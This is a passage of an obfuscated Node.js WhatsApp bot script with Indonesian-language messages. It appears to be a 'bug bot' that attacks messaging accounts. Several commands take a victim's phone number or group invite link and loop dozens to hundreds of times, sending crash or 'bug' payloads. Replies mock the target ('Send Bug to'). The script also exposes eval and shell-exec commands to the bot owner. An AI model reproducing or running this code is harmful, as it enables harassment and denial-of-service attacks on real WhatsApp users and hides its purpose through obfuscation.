          fs.writeFileSync(_0x4f880d.ATqRP, JSON.stringify(_0x4f3f0c)),
          _0x4f880d.vPhNY(
            _0x1ab283,
            "Numbe" + "r\x20" + numero + " succes add to database!",
          ));
        break;
      case _0x4f880d.kXjol:
      case _0x4f880d.PpPTb:
        if (!_0x3f0784) return _0x4f880d.Nixus(_0x1ab283, _0x4f880d.mjqyd);
        if (!_0x561577[0x0])
          return _0x4f880d.VFPrH(
            _0x1ab283,
            "Penggunaan" +
              ":\x20" +
              _0x4f880d.JlTDv(_0x3d4678, _0x1afab9) +
              (" Exam" + "ple:\n" + "\x20") +
              _0x4f880d.PyYhm(_0x3d4678, _0x1afab9) +
              " 628xx",
          );
        ((numero2 = _0x241652.split("|")[0x0].replace(/[^0-9]/g, "")),
          (numeroX = _0x22d107.indexOf(numero2)),
          (numload = _0x4f3f0c.indexOf(numero2)),
          _0x22d107.splice(numeroX, 0x1),
          _0x4f3f0c.splice(numload, 0x1),
          fs.writeFileSync(_0x4f880d.PTFhm, JSON.stringify(_0x22d107)),
          fs.writeFileSync(_0x4f880d.ATqRP, JSON.stringify(_0x4f3f0c)),
          _0x4f880d.wIrsX(
            _0x1ab283,
            "Numbe" + "r\x20" + numero2 + " succes delate to database!",
          ));
        break;
      case _0x4f880d.awgvi:
      case _0x4f880d.gmCxL: {
        if (!_0x3f0784) return _0x4f880d.GYCPe(_0x1ab283, _0x4f880d.mjqyd);
        if (!_0x561577[0x0])
          return _0x4f880d.OWfYY(
            _0x1ab283,
            "Penggunaan" +
              ":\x20" +
              _0x4f880d.gCoqO(_0x3d4678, _0x1afab9) +
              " 628xxx",
          );
        const _0x443da9 = _0x561577[0x0].replace(/[^0-9]/g, "");
        if (!_0x443da9) return _0x4f880d.lJZwL(_0x1ab283, _0x4f880d.CmHuw);
        if (_0x4f3f0c.includes(_0x443da9))
          return _0x4f880d.iaWNf(
            _0x1ab283,
            "Nomor" + "\x20" + _0x443da9 + " sudah menjadi Premium!",
          );
        return (
          _0x4f3f0c.push(_0x443da9),
          fs.writeFileSync(
            _0x4f880d.ATqRP,
            JSON.stringify(_0x4f3f0c, null, 0x2),
          ),
          _0x4f880d.wSffM(
            _0x1ab283,
            "*Success!*" +
              "\nNomo" +
              "r\x20" +
              _0x443da9 +
              " berhasil ditambahkan ke database Premium.",
          )
        );
      }
      case _0x4f880d.oCrDs:
      case _0x4f880d.lTscT:
        if (!_0x3f0784) return _0x4f880d.iKlER(_0x1ab283, _0x4f880d.mjqyd);
        if (!_0x561577[0x0])
          return _0x4f880d.bexPr(
            _0x1ab283,
            "Penggunaan" +
              "\x20" +
              _0x4f880d.usYDq(_0x3d4678, _0x1afab9) +
              " Example " +
              _0x4f880d.EtHVG(_0x3d4678, _0x1afab9) +
              " 628xx",
          );
        ((numero2 = _0x241652.split("|")[0x0].replace(/[^0-9]/g, "")),
          (numeroX = _0x4f3f0c.indexOf(numero2)),
          _0x4f3f0c.splice(numeroX, 0x1),
          fs.writeFileSync(_0x4f880d.ATqRP, JSON.stringify(_0x4f3f0c)),
          _0x4f880d.zhEMG(
            _0x1ab283,
            "Numbe" + "r\x20" + numero2 + " succes delate to database!",
          ));
        break;
      case _0x4f880d.qMFcW:
        {
          if (!_0x3f0784) return _0x4f880d.aCulv(_0x1ab283, _0x4f880d.GpeeG);
          ((_0x15b476.public = !![]),
            _0x4f880d.UrwIL(
              _0x1ab283,
              "*Success: Changed Mode from Self to Public*",
            ));
        }
        break;
      case _0x4f880d.FoOtT:
      case _0x4f880d.gWVUX:
        {
          if (!_0x3f0784) return _0x4f880d.SKOcr(_0x1ab283, _0x4f880d.GpeeG);
          ((_0x15b476.public = ![]),
            _0x4f880d.BKqGW(
              _0x1ab283,
              "*Success: Changed Mode from Public to Self*",
            ));
        }
        break;
      case _0x4f880d.AAeSL:
        {
          if (!_0x13dabd.startsWith(_0x4f880d.uQJLB)) return;
          const _0x35f3f2 = _0x13dabd
            .trim()
            .split("\x20")
            .slice(0x1)
            .join("\x20");
          if (!_0x35f3f2)
            return _0x4f880d.VZQMp(
              _0x1ab283,
              "*ex:*" +
                "\x20" +
                _0x4f880d.CfZIZ(_0x3d4678, _0x1afab9) +
                " m.chat",
            );
          let _0x415f99;
          try {
            _0x415f99 = await _0x4f880d.Cqqso(
              eval,
              "(async () => { " +
                (_0x35f3f2.startsWith(_0x4f880d.qhDZb) ? "" : _0x4f880d.qhDZb) +
                "\x20" +
                _0x35f3f2 +
                " })()",
            );
          } catch (_0x5abe29) {
            _0x415f99 = _0x5abe29;
          } finally {
            await _0x4f880d.xekPS(
              _0x1ab283,
              _0x4f880d.NSCiC(require, _0x4f880d.hDIyu).format(_0x415f99),
            );
          }
        }
        break;
      case _0x4f880d.snibp:
        {
          const _0x376d8e = _0xc768d2.quoted
              ? { [_0xc768d2.quoted.mtype]: _0xc768d2.quoted }
              : { [_0xc768d2.mtype]: _0xc768d2.message },
            _0x54fd5b = JSON.stringify(_0x376d8e, null, 0x2),
            _0x4dc5d0 = {};
          _0x4dc5d0.text = _0x54fd5b;
          const _0x3272de = {};
          ((_0x3272de.extendedTextMessage = _0x4dc5d0),
            _0x15b476.relayMessage(_0xc768d2.chat, _0x3272de, {}));
        }
        break;
      case _0x4f880d.eUvOO:
      case _0x4f880d.Jafma:
        {
          const _0x5f14d5 = _0xc768d2.quoted ? _0xc768d2.quoted : _0xc768d2,
            _0x9ca4c3 = (_0x5f14d5.msg || _0x5f14d5).mimetype || "",
            _0x1a188e = _0xc768d2.body.replace(/^\.swgrup\s*/i, "").trim(),
            _0x5138b3 = _0xc768d2.chat;
          if (/image/.test(_0x9ca4c3)) {
            const _0x5e736f = await _0x5f14d5.download(),
              _0x272adc = {};
            ((_0x272adc.image = _0x5e736f), (_0x272adc.caption = _0x1a188e));
            const _0x3b9dc1 = {};
            ((_0x3b9dc1.groupStatusMessage = _0x272adc),
              await _0x15b476.sendMessage(_0x5138b3, _0x3b9dc1),
              _0x4f880d.wIrsX(_0x1ab283, _0x4f880d.YlzEj));
          } else {
            if (/video/.test(_0x9ca4c3)) {
              const _0x5a0da1 = await _0x5f14d5.download(),
                _0x4723bc = {};
              ((_0x4723bc.video = _0x5a0da1), (_0x4723bc.caption = _0x1a188e));
              const _0xc94a86 = {};
              ((_0xc94a86.groupStatusMessage = _0x4723bc),
                await _0x15b476.sendMessage(_0x5138b3, _0xc94a86),
                _0x4f880d.Tueke(_0x1ab283, _0x4f880d.YlzEj));
            } else {
              if (/audio/.test(_0x9ca4c3)) {
                const _0x46fca0 = await _0x5f14d5.download(),
                  _0x3dcdfa = {};
                _0x3dcdfa.audio = _0x46fca0;
                const _0x3b5397 = {};
                ((_0x3b5397.groupStatusMessage = _0x3dcdfa),
                  await _0x15b476.sendMessage(_0x5138b3, _0x3b5397),
                  _0x4f880d.MtbLY(_0x1ab283, _0x4f880d.YlzEj));
              } else {
                if (_0x1a188e) {
                  const _0x2cb62f = {};
                  _0x2cb62f.text = _0x1a188e;
                  const _0x16ddbf = {};
                  ((_0x16ddbf.groupStatusMessage = _0x2cb62f),
                    await _0x15b476.sendMessage(_0x5138b3, _0x16ddbf),
                    _0x4f880d.PXMtg(_0x1ab283, _0x4f880d.YlzEj));
                } else
                  await _0x4f880d.kOWIj(
                    _0x1ab283,
                    "reply media atau tambahkan tek" +
                      "s.\nex" +
                      "ample" +
                      ":\x20" +
                      _0x4f880d.ilrGm(_0x3d4678, _0x1afab9) +
                      " (reply image/video/audio) hai ini saya",
                  );
              }
            }
          }
        }
        break;
      case _0x4f880d.NCOan:
        {
          if (!q)
            return _0x4f880d.ZEJrr(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x327ad9 = q.replace(/[^0-9]/g, "");
          if (_0x327ad9.startsWith("0"))
            return _0x4f880d.Oazut(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x39998d = _0x327ad9 + "@s.whatsapp.net";
          _0x4f880d.TwcLa(
            _0x1ab283,
            "*𝐒𝐢 𝐁𝐫𝐨 𝐒𝐮𝐝𝐚𝐡 𝐉𝐚𝐝𝐢 𝐘𝐚𝐭𝐢𝐦 😹 " + _0x39998d + "*",
          );
          for (
            let _0x3cce34 = 0x0;
            _0x4f880d.dLKaU(_0x3cce34, 0x46);
            _0x3cce34++
          ) {
            (await _0x4f880d.swFZW(_0x533ef5, _0x15b476, _0x39998d),
              await _0x4f880d.ZlTTX(_0x265019, _0x39998d),
              await _0x4f880d.dfbpW(_0x152387, _0x15b476, _0x39998d),
              await _0x4f880d.ABwcP(_0x5725ba, 0x5dc));
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.utssU:
        {
          if (!q)
            return _0x4f880d.Oazut(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x4152e5 = q.replace(/[^0-9]/g, "");
          if (_0x4152e5.startsWith("0"))
            return _0x4f880d.Nixus(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x424129 = _0x4152e5 + "@s.whatsapp.net";
          _0x4f880d.DmuaX(
            _0x1ab283,
            "*𝐒𝐢 𝐁𝐫𝐨 𝐒𝐮𝐝𝐚𝐡 𝐉𝐚𝐝𝐢 𝐘𝐚𝐭𝐢𝐦 😹 " + _0x424129 + "*",
          );
          for (
            let _0x2f3dbf = 0x0;
            _0x4f880d.tmYkp(_0x2f3dbf, 0x64);
            _0x2f3dbf++
          ) {
            const _0x1529b2 = _0x4f880d.kmkhX.split("|");
            let _0x12d68d = 0x0;
            while (!![]) {
              switch (_0x1529b2[_0x12d68d++]) {
                case "0":
                  await _0x4f880d.swFZW(_0x12d7a3, _0x15b476, _0x424129);
                  continue;
                case "1":
                  await _0x4f880d.oCBpJ(_0x4697fb, _0x15b476, _0x424129);
                  continue;
                case "2":
                  await _0x4f880d.LsQAz(_0x533ef5, _0x15b476, _0x424129);
                  continue;
                case "3":
                  await _0x4f880d.RGvIL(_0x152387, _0x15b476, _0x424129);
                  continue;
                case "4":
                  await _0x4f880d.PXMtg(_0x5725ba, 0x5dc);
                  continue;
              }
              break;
            }
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.LLbkC:
        {
          if (!q)
            return _0x4f880d.ygImG(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x1a0de0 = q.replace(/[^0-9]/g, "");
          if (_0x1a0de0.startsWith("0"))
            return _0x4f880d.epCsm(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x496391 = _0x1a0de0 + "@s.whatsapp.net";
          _0x4f880d.epCsm(
            _0x1ab283,
            "*𝐒𝐢 𝐁𝐫𝐨 𝐒𝐮𝐝𝐚𝐡 𝐉𝐚𝐝𝐢 𝐘𝐚𝐭𝐢𝐦 😹 " + _0x496391 + "*",
          );
          for (
            let _0x1c5a52 = 0x0;
            _0x4f880d.Drldj(_0x1c5a52, 0xfa);
            _0x1c5a52++
          ) {
            (await _0x4f880d.zUZMi(_0x265019, _0x496391),
              await _0x4f880d.VNlXx(_0x533ef5, _0x15b476, _0x496391),
              await _0x4f880d.Oazzh(_0x12d7a3, _0x15b476, _0x496391),
              await _0x4f880d.rQkfH(_0x5725ba, 0x64));
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.YzClY:
        {
          if (!PremOnly) return _0x4f880d.ykitj(_0x1ab283, _0x4f880d.aThRK);
          if (!q)
            return _0x4f880d.TopbV(
              _0x1ab283,
              "*Syntax Er" +
                "or*\nE" +
                "xample: " +
                _0x1afab9 +
                " https://chat.whatsapp.com/xxxx",
            );
          let _0x26b8e1 = q.trim();
          if (!_0x26b8e1.includes(_0x4f880d.XCRPt))
            return _0x4f880d.UrwIL(_0x1ab283, "*Link group tidak valid*");
          let _0x331aed = _0x26b8e1.split(_0x4f880d.WlmiW)[0x1];
          if (!_0x331aed)
            return _0x4f880d.FHDbx(_0x1ab283, "*Link group tidak valid*");
          const _0x1ad0e3 = await _0x15b476.groupGetInviteInfo(_0x331aed),
            _0x3f31fd = _0x1ad0e3["id"];
          _0x4f880d.vPhNY(
            _0x1ab283,
            "*Success Join Target" + ":\x20" + _0x3f31fd + "*",
          );
          for (
            let _0x99f0cc = 0x0;
            _0x4f880d.fFTgl(_0x99f0cc, 0x14);
            _0x99f0cc++
          ) {
            (await _0x4f880d.OLHIA(_0x1f43f6, _0x15b476, groupJid),
              await _0x4f880d.uZFlW(_0x5725ba, 0x64));
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.fuJfo:
        {
          if (!q)
            return _0x4f880d.HKikT(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x3161d3 = q.replace(/[^0-9]/g, "");
          if (_0x3161d3.startsWith("0"))
            return _0x4f880d.wIrsX(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x2b93b2 = _0x3161d3 + "@s.whatsapp.net";
          _0x4f880d.NlPkb(
            _0x1ab283,
            "*𝐃𝐎𝐍𝐄 𝐊𝐈𝐑𝐈𝐌 𝐁𝐎𝐊𝐄𝐏 𝐁𝐀𝐍𝐆 😹 " + _0x2b93b2 + "*",
          );
          for (
            let _0x2df2ac = 0x0;
            _0x4f880d.viqBn(_0x2df2ac, 0x28);
            _0x2df2ac++
          ) {
            (await _0x4f880d.gRSis(_0x554d87, _0x15b476, _0x2b93b2),
              await _0x4f880d.yneEB(_0x5725ba, 0xc8));
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.Zxkvl:
        {
          if (!q)
            return _0x4f880d.Nixus(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x4ebb02 = q.replace(/[^0-9]/g, "");
          if (_0x4ebb02.startsWith("0"))
            return _0x4f880d.ZoazT(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x4f546d = _0x4ebb02 + "@s.whatsapp.net";
          _0x4f880d.pLnSf(
            _0x1ab283,
            "*𝐒𝐢 𝐁𝐫𝐨 𝐒𝐮𝐝𝐚𝐡 𝐉𝐚𝐝𝐢 𝐘𝐚𝐭𝐢𝐦 😹 " + _0x4f546d + "*",
          );
          for (
            let _0x4a035c = 0x0;
            _0x4f880d.tmYkp(_0x4a035c, 0x14);
            _0x4a035c++
          ) {
            (await _0x4f880d.arDlX(_0x549d87, _0x15b476, _0x4f546d),
              await _0x4f880d.ECzfn(_0x5725ba, 0x5dc));
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.xjLJX:
        {
          if (!q)
            return _0x4f880d.nCCDP(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x4761c6 = q.replace(/[^0-9]/g, "");
          if (_0x4761c6.startsWith("0"))
            return _0x4f880d.ykitj(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x4145f7 = _0x4761c6 + "@s.whatsapp.net";
          _0x4f880d.qVRyY(
            _0x1ab283,
            "*𝐒𝐢 𝐁𝐫𝐨 𝐒𝐮𝐝𝐚𝐡 𝐉𝐚𝐝𝐢 𝐘𝐚𝐭𝐢𝐦 😹 " + _0x4145f7 + "*",
          );
          for (
            let _0x12546c = 0x0;
            _0x4f880d.RRnAx(_0x12546c, 0x28);
            _0x12546c++
          ) {
            (await _0x4f880d.LsQAz(_0x152387, _0x15b476, _0x4145f7),
              await _0x4f880d.MwfVw(_0x533ef5, _0x15b476, _0x4145f7),
              await _0x4f880d.DmuaX(_0x5725ba, 0x5dc));
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.gXLap:
        {
          if (!q)
            return _0x4f880d.fisic(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x3981a7 = q.replace(/[^0-9]/g, "");
          if (_0x3981a7.startsWith("0"))
            return _0x4f880d.guyUf(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x32578e = _0x3981a7 + "@s.whatsapp.net";
          const _0x47cb11 = _0x15b476.user?.["id"]
            ?.split(":")[0x0]
            ?.split("@")[0x0];
          if (_0x4f880d.EKFbs(_0x3981a7, _0x47cb11))
            return _0x4f880d.bomZS(_0x1ab283, _0x4f880d.DOgYl);
          _0x4f880d.kmgoH(
            _0x1ab283,
            "*𝐒𝐢 𝐁𝐫𝐨 𝐒𝐮𝐝𝐚𝐡 𝐉𝐚𝐝𝐢 𝐘𝐚𝐭𝐢𝐦 😹 " + _0x32578e + "*",
          );
          for (
            let _0x429829 = 0x0;
            _0x4f880d.EiUmB(_0x429829, 0x46);
            _0x429829++
          ) {
            (await _0x4f880d.KmRfz(_0x4697fb, _0x15b476, _0x32578e),
              await _0x4f880d.zeyHy(_0x4569c0, sock, _0x32578e),
              await _0x4f880d.IdtgV(_0x12d7a3, _0x15b476, _0x32578e),
              await _0x4f880d.WZRyp(_0x5725ba, 0x64));
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.PxqCG:
        {
          if (!q)
            return _0x4f880d.rtnil(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x1bf45d = q.replace(/[^0-9]/g, "");
          if (_0x1bf45d.startsWith("0"))
            return _0x4f880d.boPSj(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0xda193e = _0x1bf45d + "@s.whatsapp.net";
          _0x4f880d.SQGaL(
            _0x1ab283,
            "*𝐒𝐢 𝐁𝐫𝐨 𝐒𝐮𝐝𝐚𝐡 𝐉𝐚𝐝𝐢 𝐘𝐚𝐭𝐢𝐦 😹 " + _0xda193e + "*",
          );
          for (
            let _0x4a777d = 0x0;
            _0x4f880d.EiUmB(_0x4a777d, 0x3c);
            _0x4a777d++
          ) {
            (await _0x4f880d.zeyHy(_0x3e0257, _0x15b476, _0xda193e),
              await _0x4f880d.gRSis(_0x152387, _0x15b476, _0xda193e),
              await _0x4f880d.Cqqso(_0x5725ba, 0x5dc));
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.nHJQc:
        {
          _0x4f880d.GVRpC(
            _0x1ab283,
            ":\n\n *" +
              "https://whatsapp.com/channel/0029Vb85tzaISTkTCEnZh" +
              "U2E*\n" +
              "*FOLLOW SALURAN MIMIN GUYS BIAR DAPET INFO UPDATE SCRIPT NYA*",
          );
        }
        break;
      case _0x4f880d.FcEhO:
        {
          if (!q)
            return _0x4f880d.SKOcr(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x1e3756 = q.replace(/[^0-9]/g, "");
          if (_0x1e3756.startsWith("0"))
            return _0x4f880d.xXYLN(
              _0x1ab283,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1afab9 + " 628xxx",
            );
          let _0x2b7912 = _0x1e3756 + "@s.whatsapp.net";
          _0x4f880d.SQGaL(
            _0x1ab283,
            "*Success! Send Bug t" + "o\x20" + _0x2b7912 + "*",
          );
          for (
            let _0x40ca47 = 0x0;
            _0x4f880d.KbDjM(_0x40ca47, 0x78);
            _0x40ca47++
          ) {
            const _0x24fbf0 = _0x4f880d.Dwzxm.split("|");
            let _0x4ebdbf = 0x0;
            while (!![]) {
              switch (_0x24fbf0[_0x4ebdbf++]) {
                case "0":
                  await _0x4f880d.gRSis(_0x4697fb, _0x15b476, _0x2b7912);
                  continue;
                case "1":
                  await _0x4f880d.BaKFa(_0x533ef5, _0x15b476, _0x2b7912);
                  continue;
                case "2":
                  await _0x4f880d.yuXat(_0x152387, _0x15b476, _0x2b7912);
                  continue;
                case "3":
                  await _0x4f880d.haCpa(_0x5877dd, _0x15b476, _0x2b7912);
                  continue;
                case "4":
                  await _0x4f880d.jffiU(_0x5725ba, 0x5dc);
                  continue;
              }
              break;
            }
          }
          console.log(chalk.red.bold(_0x4f880d.ieGYu));
        }
        break;
      case _0x4f880d.gnHqu: {
        try {
          const _0x1618fa = _0x4f880d
              .KABAK(
                String,
                _0xc768d2.text ||
                  _0xc768d2.body ||
                  _0xc768d2.message?.conversation ||
                  _0xc768d2.message?.extendedTextMessage?.text ||
                  "",
              )
              .trim(),
            _0x7ac243 = _0x1618fa.match(
              /https?:\/\/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)/i,
            );
          if (!_0x7ac243) {
            const _0x25ab62 = {};
            return (
              (_0x25ab62.text =
                "❌ LINK GRUP TIDAK DITEMUK" +
                "AN\n\nG" +
                "unaka" +
                "n:\n.c" +
                "ekidgrup https://chat.whatsapp.com/xxxxx" +
                "\n\nCon" +
                "toh:\n" +
                ".cekidgrup https://chat.whatsapp.com/AbCdEf12" +
                "3456\n" +
                "*@DapzyOfficial*"),
              await _0x15b476.sendMessage(_0xc768d2.chat, _0x25ab62, {
                quoted: _0xc768d2,
              })
            );
          }
          const _0x35c276 = _0x7ac243[0x1],
            _0x532713 = await _0x15b476.groupGetInviteInfo(_0x35c276);
          if (!_0x532713 || !_0x532713["id"]) {
            const _0xbae3a2 = {};
            return (
              (_0xbae3a2.text = _0x4f880d.yvGUu),
              await _0x15b476.sendMessage(_0xc768d2.chat, _0xbae3a2, {
                quoted: _0xc768d2,
              })
            );
          }
          const _0x23e06f = _0x532713["id"],
            _0x2efe6a = _0x532713.subject || _0x532713.name || _0x4f880d.SMadu,
            _0x5e5c03 = {};
          return (
            (_0x5e5c03.text =
              "━━━〔 📋 INFO GRUP 〕━━" +
              "━\n┃ 👥" +
              " Nama Grup" +
              ":\n┃ " +
              _0x2efe6a +
              ("\n┃ 🆔 " + "Group" + " ID:\n" + "┃\x20") +
              _0x23e06f +
              ("\n┃ 🔗 " + "Link:" + "\n┃ ht" + "tps://chat.whatsapp.com/") +
              _0x35c276 +
              ("\n╰━━━" + "━━━━━━━━━━━")),
            await _0x15b476.sendMessage(_0xc768d2.chat, _0x5e5c03, {
              quoted: _0xc768d2,
            })
          );
        } catch (_0x47e0cf) {
          return (
            console.error(_0x4f880d.jzBlj, _0x47e0cf),
            await _0x15b476.sendMessage(
              _0xc768d2.chat,
              {
                text:
                  "❌ GAGAL MENGAMBIL ID GRUP" +
                  "\n\nKem" +
                  "ungkinan penyeb" +
                  "ab:\n•" +
                  " Link grup sudah tidak va" +
                  "lid\n•" +
                  " Link undangan sudah kedaluwar" +
                  "sa\n• " +
                  "Grup tidak dapat dia" +
                  "kses\n" +
                  "• WhatsApp menolak permin" +
                  "taan\n" +
                  "\nErro" +
                  "r:\n" +
                  (_0x47e0cf?.message || _0x4f880d.cmKRK(String, _0x47e0cf)),
              },
              { quoted: _0xc768d2 },
            )
          );
        }
        break;
      }
      case _0x4f880d.BbwSM: {
        const _0x26341a = _0x4f880d.CajuZ(q, "").trim();
        if (!_0xc768d2.isGroup && !_0x26341a) {
          const _0x50cb9b = {};
          return (
            (_0x50cb9b.text = _0x4f880d.akrqm),
            await _0x15b476.sendMessage(_0xc768d2.chat, _0x50cb9b, {
              quoted: _0xc768d2,
            })
          );
        }
        if (!_0x3325c1) {
          const _0x56b5ca = {};
          return (
            (_0x56b5ca.text = _0x4f880d.ojhia),
            await _0x15b476.sendMessage(_0xc768d2.chat, _0x56b5ca, {
              quoted: _0xc768d2,
            })
          );
        }
        try {
          let _0x531bb9 = _0x26341a || _0xc768d2.chat;
          if (!_0x531bb9.endsWith(_0x4f880d.RAuBG)) {
            const _0x524231 = _0x531bb9.match(
              /chat\.whatsapp\.com\/([A-Za-z0-9_-]+)/i,
            );
            if (!_0x524231) {
              const _0x11166b = {};
              return (
                (_0x11166b.text = _0x4f880d.UblUl),
                await _0x15b476.sendMessage(_0xc768d2.chat, _0x11166b, {
                  quoted: _0xc768d2,
                })
              );
            }
            const _0x3b9d4d = await _0x15b476.groupGetInviteInfo(
              _0x524231[0x1],
            );
            _0x531bb9 = _0x3b9d4d["id"];
          }
          (_0x4f880d.uZFlW(
            _0x1ab283,
            "*Success Join Target" + ":\x20" + _0x531bb9 + "*",
          ),
            await _0x4f880d.arDlX(_0x1f43f6, _0x15b476, _0x531bb9));
        } catch (_0x57f56f) {
          return (
            console.log(_0x57f56f),
            await _0x15b476.sendMessage(
              _0xc768d2.chat,
              { text: _0x4f880d.WBlXB(String, _0x57f56f) },
              { quoted: _0xc768d2 },
            )
          );
        }
        console.log(chalk.red.bold(_0x4f880d.ieGYu));
        break;
      }
      default:
        if (_0x13dabd.startsWith("=>")) {
          if (!_0x3f0784) return;
          function _0xb930b1(_0x5bc4d6) {
            const _0x4f9c40 = _0x335bb6;
            return (
              (sat = JSON.stringify(_0x5bc4d6, null, 0x2)),
              (bang = util.format(sat)),
              _0x4f880d.xbPOZ(sat, undefined) &&
                (bang = util.format(_0x5bc4d6)),
              _0x4f880d.oMZxj(_0x1ab283, bang)
            );
          }
          try {
            _0x4f880d.wlCIn(
              _0x1ab283,
              util.format(
                _0x4f880d.UmWwE(
                  eval,
                  "(async () => { retur" +
                    "n\x20" +
                    _0x13dabd.slice(0x3) +
                    " })()",
                ),
              ),
            );
          } catch (_0x473b46) {
            _0x4f880d.nCCDP(_0x1ab283, _0x4f880d.HKikT(String, _0x473b46));
          }
        }
        if (_0x13dabd.startsWith(">")) {
          if (!_0x3f0784) return;
          try {
            let _0x45f715 = await _0x4f880d.NhnWF(eval, _0x13dabd.slice(0x2));
            if (_0x4f880d.FUqSh(typeof _0x45f715, _0x4f880d.NZfFO))
              _0x45f715 = _0x4f880d
                .vrinh(require, _0x4f880d.hDIyu)
                .inspect(_0x45f715);
            await _0x4f880d.Oazut(_0x1ab283, _0x45f715);
          } catch (_0x1eebbc) {
            await _0x4f880d.lJZwL(
              _0x1ab283,
              _0x4f880d.vrinh(String, _0x1eebbc),
            );
          }
        }
        if (_0x13dabd.startsWith("$")) {
          if (!_0x3f0784) return;
          _0x4f880d
            .boPSj(require, _0x4f880d.nqLJk)
            .exec(_0x13dabd.slice(0x2), (_0x99a031, _0x5bf635) => {
              const _0x29e844 = _0x335bb6;
              if (_0x99a031) return _0x4f880d.VZQMp(_0x1ab283, "" + _0x99a031);
              if (_0x5bf635) return _0xc768d2.reply(_0x5bf635);
            });
        }
    }
  } catch (_0x5ac998) {
    (_0x15b476.sendMessage(
      _0xc768d2.chat,
      { text: _0x4f880d.wlCIn(require, _0x4f880d.hDIyu).format(_0x5ac998) },
      { quoted: _0xc768d2 },
    ),
      console.log(
        _0x4f880d.GJbAF(
          _0x4f880d.LXjFE(_0x4f880d.ndyqv, _0x5ac998),
          _0x4f880d.grXbm,
        ),
      ));
  }
};
let file = require.resolve(__filename);
require("fs").watchFile(file, () => {
  const _0x1f8d36 = _0x8cdabf,
    _0x43e529 = {
      WJLAQ: function (_0x42790a, _0x1e5117) {
        return _0x42790a(_0x1e5117);
      },
      aZngO: function (_0x4f4f12, _0x51b94a) {
        return _0x4f4f12 + _0x51b94a;
      },
      LvUFa: function (_0x13bd7b, _0xe91833) {
        return _0x13bd7b + _0xe91833;
      },
      mjzAw: "\u001b[0;3" + "2m",
      vQyuo: " \u001b[1;" + "32mupdated" + "!\u001b[0m",
    };
  (_0x43e529.WJLAQ(require, "fs").unwatchFile(file),
    console.log(
      _0x43e529.aZngO(
        _0x43e529.LvUFa(_0x43e529.mjzAw, __filename),
        _0x43e529.vQyuo,
      ),
    ),
    delete require.cache[file],
    _0x43e529.WJLAQ(require, file));
});
